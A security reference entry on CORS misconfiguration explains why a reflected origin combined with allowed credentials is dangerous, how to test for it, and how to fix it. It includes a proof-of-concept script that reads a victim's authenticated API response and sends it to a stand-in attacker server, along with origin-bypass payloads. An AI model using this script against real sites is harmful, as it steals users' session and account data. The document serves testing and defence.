# CORS Misconfiguration

> **Summary:** A too-permissive Cross-Origin Resource Sharing policy lets a malicious website read
> a victim's authenticated responses from the target. **CWE-942**.

## What it is
The Same-Origin Policy stops site A's JavaScript from reading site B's responses. CORS relaxes
this *deliberately* via `Access-Control-Allow-Origin` (ACAO). If the server **reflects any
Origin** and also sends `Access-Control-Allow-Credentials: true`, any attacker site can make the
victim's browser send its cookies to the target and **read the response** — session data,
account info, CSRF tokens.

## How it works (the mechanics)
Browser sends `Origin: https://evil.com`. Server replies:
```
Access-Control-Allow-Origin: https://evil.com     <- reflected!
Access-Control-Allow-Credentials: true
```
Now `evil.com` can run `fetch('https://target/api/me', {credentials:'include'})` and read the
authenticated JSON. The dangerous bit is the **combination** of a reflected/arbitrary origin
*and* credentials.

## How an attacker thinks
1. "Does the API send CORS headers?"
2. "Does it reflect my Origin — or trust `null`, a suffix, or a substring of the real domain?"
3. "Are credentials allowed?" If yes + arbitrary origin → critical.
4. "What sensitive data can I read cross-origin?" Build the PoC page.

## How to find & prove it (every variant)
- **Passive:** the *CORS Misconfiguration* workflow flags dangerous ACAO/credentials combos.
- **Active:** the *CORS Test* workflow sends attacker origins (`evil.com`, `null`, suffix/substring
  variants) and confirms reflection.
- **Payloads:** `payloads/` CORS origins are built into the workflows.
- **Prove it** with a minimal PoC page on an origin you control:
  ```html
  <script>
  fetch('https://TARGET/api/me',{credentials:'include'})
    .then(r=>r.text()).then(d=>fetch('https://YOUR-OOB/?'+encodeURIComponent(d)));
  </script>
  ```
  Showing the victim's data arriving at your server = confirmed, high-impact.
- Test trust-check bypasses: `null` origin (sandboxed iframe), `target.com.evil.com` (suffix),
  `eviltarget.com` (substring), scheme downgrade.

## Impact & escalation
Theft of authenticated data cross-origin → account data exposure, CSRF-token theft enabling
state-changing attacks, and account takeover when combined with other bugs.

## How to fix it (blue team)
1. **Allow-list exact origins**; never reflect `Origin` blindly; never use `*` for authenticated
   endpoints.
2. **Never pair** a reflected/`*` origin with `Access-Control-Allow-Credentials: true`.
3. Reject the `null` origin.
4. Validate the **full origin** (scheme + host + port), not a substring/suffix.

## References
- PortSwigger CORS labs: https://portswigger.net/web-security/cors
- OWASP CORS: https://owasp.org/www-community/attacks/CORS_OriginHeaderScrutiny
